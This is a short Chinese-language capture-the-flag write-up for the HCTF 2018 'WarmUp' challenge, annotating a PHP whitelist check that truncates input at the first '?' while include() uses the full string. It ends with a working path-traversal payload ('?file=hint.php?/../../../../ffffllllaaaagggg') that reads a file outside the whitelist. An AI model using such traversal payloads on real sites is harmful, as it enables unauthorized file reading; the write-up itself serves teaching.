# **[HCTF 2018]WarmUp**



解题思路：

1.在进入网站后，只有一个笑脸存在，那么我们可以去试着看看网站源码；



2.在 F12 后，在“源代码”中发现有【source.php】，这是一个暴露口，试着在网站url后添加；



3.发现 source.php 中的源代码；



4.在其中又发现 hint.php 这个线索，输入后显示“flag not here, and flag in ffffllllaaaagggg”；



5.源代码分析：

    // 1. 定义白名单，只允许看 source.php 和 hint.php
    $whitelist = ["source"=>"source.php","hint"=>"hint.php"];
    
    // 2. 第一次检查：如果 page 是数组，或者含有 ' ' (空格) 之类的，直接拒绝
    if (!isset($page) || !is_string($page)) { ... return false; }
    
    // 3. 第二次检查：看看你传的 page 是不是完全等于白名单里的名字
    if (in_array($page, $whitelist)) { return true; } // 如果是，放行
    
    // 4. 第一次截断（核心！）
    $_page = mb_substr($page, 0, mb_strpos($page . '?', '?'));
    // 这句话的意思是：在你的输入末尾加个问号，然后找到第一个问号的位置，把问号前面的内容截取出来。
    // 比如你输入：hint.php?/../../../flag
    // 它截取出来的 $_page 就是：hint.php
    
    // 5. 第三次检查：截取出来的东西在白名单里吗？在，就放行！
    if (in_array($_page, $whitelist)) { return true; }
    
    // 6. 后面的代码是 URL 解码后再检查一遍，逻辑同上。
    
    // 7. 最终的致命漏洞：
      if (! empty($_REQUEST['file'])
            && is_string($_REQUEST['file'])
            && emmm::checkFile($_REQUEST['file'])
        ) {
            include $_REQUEST['file'];//这个地方
            exit;
        } else {
            echo "<br><img src=\"https://i.loli.net/2018/11/01/5bdb0d93dc794.jpg\" />";
        }  
    // 重点来了！它最终执行（include）的，是你传进来的【完整原样】的 $file，
    // 而不是它截断后检查过的 $_page！

也就是说，它只检查第一个"?"前面是否为白名单的 hint.php/source.php 的这两个文件；



6.构造 payload :

于是我们就可以构造出在白名单下的不检验file后面内容（退层去找）的 payload :

即：/?file=hint.php?/../../../../ffffllllaaaagggg

于是就得到了 flag 












